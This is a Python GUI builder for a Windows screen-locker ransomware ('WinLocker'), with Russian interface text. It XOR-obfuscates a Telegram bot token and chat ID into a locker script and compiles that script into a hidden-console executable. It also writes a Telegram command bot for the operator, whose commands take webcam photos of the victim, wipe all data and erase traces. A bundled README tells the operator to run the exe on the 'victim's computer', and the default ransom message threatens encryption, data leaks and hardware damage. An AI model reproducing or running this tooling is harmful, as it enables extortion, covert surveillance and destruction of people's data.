import hashlib
import json
import os
import shutil
import subprocess
import sys
import threading
import tkinter as tk
from tkinter import filedialog, messagebox
import webbrowser

try:
    from PIL import Image, ImageTk
except ImportError:
    pass

HERE = os.path.dirname(os.path.abspath(__file__))
LOCKER = os.path.join(HERE, "locker.py")

BG = "#121212"
FG = "#e0e0e0"
LABEL_FG = "#cccccc"
INPUT_BG = "#121212"
INPUT_BORDER = "#333333"
BTN_BG = "#444444"

FONT_MAIN = ("Consolas", 10)
FONT_LABEL = ("Consolas", 10)
FONT_BTN = ("Consolas", 12, "bold")


def sha256(text):
    return hashlib.sha256(text.encode("utf-8")).hexdigest()


def safe_name(name):
    keep = "-_() "
    cleaned = "".join(c for c in name if c.isalnum() or c in keep).strip()
    return cleaned or "WindowsSecurity"


def encrypt(s, k=42):
    return "".join(chr(ord(c) ^ k) for c in s)


class BuilderApp:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("Builder WinLocker by Skylone_")
        self.root.geometry("1050x700")
        self.root.configure(bg=BG)
        self.root.resizable(False, False)

        try:
            icon_path = os.path.join(HERE, "img.png")
            if os.path.exists(icon_path):
                self.icon_img = tk.PhotoImage(file=icon_path)
                self.root.iconphoto(True, self.icon_img)
        except Exception:
            pass

        self.app_name = tk.StringVar(value="WindowsSecurity")
        self.title_text = tk.StringVar(value="Windows заблокирован")
        self.password = tk.StringVar(value="1337")
        self.attempt_delay = tk.StringVar(value="60")

        self.tg_token = tk.StringVar(value="0000000000000000000000000000000000000000000000")
        self.tg_chat = tk.StringVar(value="0000000000")

        self.logo_path = tk.StringVar(value="img.png")
        self.sound_path = tk.StringVar(value="sound.mp3")

        self._build_ui()
        self._center_window()

    def _center_window(self):
        self.root.update_idletasks()
        w = self.root.winfo_width()
        h = self.root.winfo_height()
        x = (self.root.winfo_screenwidth() // 2) - (w // 2)
        y = (self.root.winfo_screenheight() // 2) - (h // 2)
        self.root.geometry(f"{w}x{h}+{x}+{y}")

    def _bind_keys(self, widget):
        def paste(event):
            try: widget.event_generate("<<Paste>>")
            except tk.TclError: pass
            return "break"
        def copy(event):
            widget.event_generate("<<Copy>>")
            return "break"
        def select_all(event):
            widget.event_generate("<<SelectAll>>")
            return "break"

        widget.bind("<Control-v>", paste); widget.bind("<Control-V>", paste); widget.bind("<Control-м>", paste); widget.bind("<Control-М>", paste)
        widget.bind("<Control-c>", copy); widget.bind("<Control-C>", copy); widget.bind("<Control-с>", copy); widget.bind("<Control-С>", copy)
        widget.bind("<Control-a>", select_all); widget.bind("<Control-A>", select_all); widget.bind("<Control-ф>", select_all); widget.bind("<Control-Ф>", select_all)

    def _create_entry(self, x, y, label_text, var, width=400):
        tk.Label(self.canvas, text=label_text, bg=BG, fg=LABEL_FG, font=FONT_LABEL).place(x=x, y=y)
        entry = tk.Entry(self.canvas, textvariable=var, bg=INPUT_BG, fg="#888", font=FONT_MAIN,
                         relief="flat", highlightthickness=1, highlightbackground=INPUT_BORDER,
                         highlightcolor="#666", insertbackground="white")
        entry.place(x=x, y=y+22, width=width, height=28)
        self._bind_keys(entry)
        return entry

    def _create_file_entry(self, x, y, label_text, var, filetypes, width=450):
        tk.Label(self.canvas, text=label_text, bg=BG, fg=LABEL_FG, font=FONT_LABEL).place(x=x, y=y)
        entry = tk.Entry(self.canvas, textvariable=var, bg=INPUT_BG, fg="#888", font=FONT_MAIN,
                         relief="flat", highlightthickness=1, highlightbackground=INPUT_BORDER,
                         highlightcolor="#666", insertbackground="white")
        entry.place(x=x, y=y+22, width=width-85, height=28)
        self._bind_keys(entry)

        def pick():
            path = filedialog.askopenfilename(filetypes=filetypes)
            if path: var.set(path)

        btn = tk.Button(self.canvas, text="выбрать", command=pick, bg=BTN_BG, fg="white", relief="flat",
                        font=FONT_LABEL, cursor="hand2", highlightthickness=1, highlightbackground="#555")
        btn.place(x=x+width-75, y=y+22, width=75, height=28)

    def _build_ui(self):
        self.canvas = tk.Canvas(self.root, bg=BG, highlightthickness=0)
        self.canvas.pack(fill="both", expand=True)

        try:
            img_path = os.path.join(HERE, "img.png")
            if os.path.exists(img_path):
                original = Image.open(img_path).convert("RGBA")
                new_size = (int(original.width * 0.6), int(original.height * 0.6))
                original = original.resize(new_size, Image.Resampling.LANCZOS)
                bg_img = Image.new("RGBA", original.size, (18, 18, 18, 255))
                blended = Image.blend(bg_img, original, 0.05)
                self.bg_photo = ImageTk.PhotoImage(blended)
                self.canvas.create_image(525, 350, image=self.bg_photo, anchor="center", tags="bg_img")
        except Exception:
            pass

        x1 = 50
        self._create_entry(x1, 40, "Название файла", self.app_name)
        self._create_entry(x1, 110, "Заголовок на экране блокировки:", self.title_text)
        self._create_entry(x1, 180, "Пароль для разблокировки:", self.password)
        self._create_entry(x1, 250, "Задержка после попытки (сек):", self.attempt_delay)
        self._create_entry(x1, 320, "Telegram Bot Token:", self.tg_token)
        self._create_entry(x1, 390, "Telegram ID:", self.tg_chat)

        x2 = 550
        tk.Label(self.canvas, text="Текст сообщения:", bg=BG, fg=LABEL_FG, font=FONT_LABEL).place(x=x2, y=40)

        self.threat_text_widget = tk.Text(self.canvas, bg=INPUT_BG, fg="#888", font=FONT_MAIN,
                                          relief="flat", highlightthickness=1, highlightbackground=INPUT_BORDER,
                                          highlightcolor="#666", insertbackground="white", wrap="word")
        self.threat_text_widget.place(x=x2, y=62, width=450, height=230)
        self._bind_keys(self.threat_text_widget)
        self.threat_text_widget.insert("1.0", "Упс! Вы подверглись хакерской атаке и теперь Ваш компьютер заблокирован, а все имеющиеся диски и файлы на них зашифрованы хакерской группировкой. Любые действия, связанные с попыткой наебать систему нанесут непоправимый вред Вашему компьютеру и приведут к потере всех важных файлов без возможности восстановления.\nПри попытке снять блокировку все ваши данные будут выгружены в сеть и будет подана рекурсивная нагрузка на ваш процессор, что приведет к его неисправности. У вас есть 48 часов с момента запуска чтобы ввести код.")

        self._create_file_entry(x2, 320, "Иконка для .exe:", self.logo_path, [("Изображения", "*.png *.jpg *.jpeg *.ico")])
        self._create_file_entry(x2, 390, "Звук при запуске:", self.sound_path, [("Аудио", "*.mp3 *.wav")])

        self.build_btn = tk.Button(self.canvas, text="СОБРАТЬ .EXE", command=self._build_clicked,
                                   bg=BTN_BG, fg="#fff", activebackground="#555555",
                                   activeforeground="white", relief="flat", cursor="hand2",
                                   font=FONT_BTN, padx=60, pady=12)
        self.build_btn.place(relx=0.5, y=560, anchor="center")

        github_lbl = tk.Label(self.canvas, text="GitHub", bg=BG, fg="#666", font=FONT_MAIN, cursor="hand2")
        github_lbl.place(x=50, y=650)
        github_lbl.bind("<Button-1>", lambda e: webbrowser.open_new_tab("https://github.com/zxc-skylone/winlocker"))
        github_lbl.bind("<Enter>", lambda e: github_lbl.config(fg="#ffffff"))
        github_lbl.bind("<Leave>", lambda e: github_lbl.config(fg="#666666"))

        tk.Label(self.canvas, text="V2.4", bg=BG, fg="#666", font=FONT_MAIN).place(x=1000, y=650, anchor="e")

        self.status = tk.Label(self.canvas, text="", fg="#9ca3af", bg=BG, font=("Segoe UI", 9))
        self.status.place(relx=0.5, y=650, anchor="center")

    def _set_status(self, text, color="#9ca3af"):
        self.status.config(text=text, fg=color)
        self.root.update_idletasks()

    def _build_clicked(self):
        if not os.path.exists(LOCKER):
            messagebox.showerror("Ошибка", "Не найден locker.py рядом с билдером")
            return
        self.build_btn.config(state="disabled")
        threading.Thread(target=self._build, daemon=True).start()

    def _build(self):
        log_path = os.path.join(HERE, "build_error.log")
        if os.path.exists(log_path): os.remove(log_path)

        try:
            name = safe_name(self.app_name.get())
            logo_src = self.logo_path.get().strip()
            sound_src = self.sound_path.get().strip()
            work = os.path.join(HERE, "_build")
            if os.path.exists(work):
                shutil.rmtree(work)
            os.makedirs(work, exist_ok=True)

            chat_val = self.tg_chat.get().strip()
            token_val = self.tg_token.get().strip()

            enc_token = encrypt(token_val)
            enc_chat = encrypt(chat_val)

            with open(LOCKER, "r", encoding="utf-8") as f:
                locker_src = f.read()

            locker_src = locker_src.replace('_ENC_TOKEN = ""', f'_ENC_TOKEN = "{enc_token}"')
            locker_src = locker_src.replace('_ENC_CHAT = ""', f'_ENC_CHAT = "{enc_chat}"')

            with open(os.path.join(work, "locker.py"), "w", encoding="utf-8") as f:
                f.write(locker_src)

            snd_name = ""
            add_data = []

            if os.path.exists(sound_src):
                snd_name = os.path.basename(sound_src)
                shutil.copy2(sound_src, os.path.join(work, snd_name))
                add_data.append(f"--include-data-file={snd_name}={snd_name}")

            cfg = {
                "title": self.title_text.get() or "Windows заблокирован",
                "password_hash": sha256(self.password.get()),
                "attempt_delay_seconds": int(float(self.attempt_delay.get() or 60)),
                "threat_text": self.threat_text_widget.get("1.0", tk.END).strip(),
                "sound_file": snd_name
            }
            cfg_path = os.path.join(work, "lock_config.json")
            with open(cfg_path, "w", encoding="utf-8") as f:
                json.dump(cfg, f, ensure_ascii=False, indent=2)
            add_data.append("--include-data-file=lock_config.json=lock_config.json")

            wallpaper_src = None
            for cand in ("backraund.png", "background.png", "img.png"):
                p = os.path.join(HERE, cand)
                if os.path.exists(p):
                    wallpaper_src = p
                    break
            if not wallpaper_src and logo_src and os.path.exists(logo_src):
                wallpaper_src = logo_src

            if wallpaper_src:
                shutil.copy2(wallpaper_src, os.path.join(work, "backraund.png"))
                add_data.append("--include-data-file=backraund.png=backraund.png")

            img_src = os.path.join(HERE, "img.png")
            if os.path.exists(img_src):
                shutil.copy2(img_src, os.path.join(work, "img.png"))
                add_data.append("--include-data-file=img.png=img.png")

            self._set_status("Генерация файлов бота...")
            bot_dir = os.path.join(HERE, "dist", f"{name}_bot")
            os.makedirs(bot_dir, exist_ok=True)

            bot_code = f'''# -*- coding: utf-8 -*-
import sys
import telebot

BOT_TOKEN = "{token_val}"
MY_CHAT_ID = str({chat_val})

bot = telebot.TeleBot(BOT_TOKEN)

@bot.message_handler(commands=['start', 'help'])
def send_welcome(message):
    if str(message.chat.id) != MY_CHAT_ID:
        return
    bot.reply_to(
        message,
        "\\U0001F510 *Locker Bot*\\n\\n"
        "/photo — сделать фото\\n"
        "/status — статус ПК\\n"
        "/del_locker — удалить винлокер и следы\\n"
        "/del_permanently — УДАЛИТЬ ВСЕ ДАННЫЕ И ПЕРЕЗАГРУЗИТЬ\\n"
        "/help — эта справка",
        parse_mode="Markdown"
    )

@bot.message_handler(commands=['photo'])
def cmd_photo(message):
    if str(message.chat.id) != MY_CHAT_ID: return
    bot.reply_to(message, "\\U0001F4F8 Отправляю запрос на фото (доступно только когда .exe запущен на ПК)")

@bot.message_handler(commands=['status'])
def cmd_status(message):
    if str(message.chat.id) != MY_CHAT_ID: return
    bot.reply_to(message, "\\U0001F7E2 Запрос статуса отправлен (доступно только когда .exe запущен на ПК)")

@bot.message_handler(commands=['del_locker'])
def cmd_del(message):
    if str(message.chat.id) != MY_CHAT_ID: return
    bot.reply_to(message, "\\U0001F5D1\\uFE0F Команда на удаление винлокера отправлена (доступно только когда .exe запущен на ПК)")

@bot.message_handler(commands=['del_permanently'])
def cmd_del_perm(message):
    if str(message.chat.id) != MY_CHAT_ID: return
    bot.reply_to(message, "\\U0001F480 Команда на полное удаление отправлена (доступно только когда .exe запущен на ПК)")

def main():
    print("=" * 60)
    print("  Бот запущен и слушает команды")
    print("=" * 60)
    print()

    try:
        me = bot.get_me()
        print(f"[OK] Токен верный: @{{me.username}} (id={{me.id}})")
    except Exception as e:
        print(f"[ERR] Ошибка токена: {{e}}")
        input("\\nEnter для выхода...")
        return

    try:
        bot.delete_webhook(drop_pending_updates=True)
        print("[OK] Очередь обновлений очищена")
    except Exception:
        pass

    print("\\nОжидание команд... (Напиши /help в Telegram)")
    print("Для выхода нажми Ctrl+C\\n")
    bot.infinity_polling()

if __name__ == '__main__':
    main()
'''
            with open(os.path.join(bot_dir, "bot.py"), "w", encoding="utf-8") as f:
                f.write(bot_code)

            bot_bat = '''@echo off
chcp 65001 >nul
title Bot Setup Verifier
echo ============================================================
echo  Проверка настройки Telegram-бота
echo ============================================================
echo.
echo [1/2] Установка библиотеки pyTelegramBotAPI...
py -m pip install pyTelegramBotAPI
echo.
echo [2/2] Запуск бота...
py bot.py
pause
'''
            with open(os.path.join(bot_dir, "start_bot.bat"), "w", encoding="utf-8") as f:
                f.write(bot_bat)

            readme = f"""=== {name} — инструкция ===

[ ПОРЯДОК ЗАПУСКА ]

ШАГ 1.  Запусти  start_bot.bat
ШАГ 2.  Запусти  {name}.exe  на компьютере жертвы

[ КОМАНДЫ В БОТЕ ]

/photo   — свежее фото с камеры жертвы
/status  — текущий статус ПК
/del_locker — остановить блокировку и удалить все следы
/del_permanently — ПОЛНОЕ УДАЛЕНИЕ ВСЕХ ДАННЫХ (ОПАСНО)
/help    — показать список команд

Файл для запуска: {name}.exe
"""
            with open(os.path.join(bot_dir, "README.txt"), "w", encoding="utf-8") as f:
                f.write(readme)

            icon_arg = []
            if logo_src and os.path.exists(logo_src):
                ico_path = self._make_icon(logo_src, work)
                if ico_path: icon_arg = [f"--windows-icon-from-ico={ico_path}"]

            self._set_status("Установка Nuitka, OpenCV, Pillow...")
            subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", "nuitka", "zstandard", "ordered-set", "opencv-python-headless", "pillow"], check=True)

            self._set_status("Компиляция C++...")

            cmd = [
                sys.executable, "-m", "nuitka",
                "--onefile",
                "--onefile-no-compression",
                "--windows-console-mode=disable",
                "--enable-plugin=tk-inter",
                "--assume-yes-for-downloads",
                f"--output-dir={os.path.join(HERE, 'dist')}",
                f"--output-filename={name}.exe",
                "--remove-output",
                "--include-package=cv2",
                "--include-package=PIL"
            ]

            cmd += add_data
            cmd += icon_arg
            cmd.append("locker.py")

            with open(log_path, "w", encoding="utf-8") as log_file:
                process = subprocess.Popen(cmd, cwd=work, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, creationflags=0x08000000)
                for line in process.stdout:
                    log_file.write(line)
                    if "FATAL" in line:
                        self._set_status(f"Критическая ошибка компилятора...", "#f87171")
                process.wait()

            if process.returncode != 0:
                raise Exception(f"Ошибка сборки. Читай build_error.log")

            out = os.path.join(HERE, "dist", name + ".exe")
            if os.path.exists(out):
                self._set_status(f"Готово! Файл: {out}", "#34d399")
                messagebox.showinfo("Готово", f"EXE собран: {out}\n\nБот с инструкцией: {bot_dir}")
            else:
                raise Exception("EXE не найден.")

        except Exception as e:
            self._set_status(f"Ошибка: {e}", "#f87171")
            messagebox.showerror("Ошибка", f"Сборка не удалась:\n{e}")
        finally:
            self.build_btn.config(state="normal")

    def _make_icon(self, src, work):
        try:
            from PIL import Image
            img = Image.open(src).convert("RGBA")
            ico_path = os.path.join(work, "app.ico")
            img.save(ico_path, format="ICO", sizes=[(16, 16), (32, 32), (48, 48), (64, 64), (128, 128), (256, 256)])
            return ico_path
        except: return None

    def run(self):
        self.root.mainloop()


if __name__ == "__main__":
    BuilderApp().run()
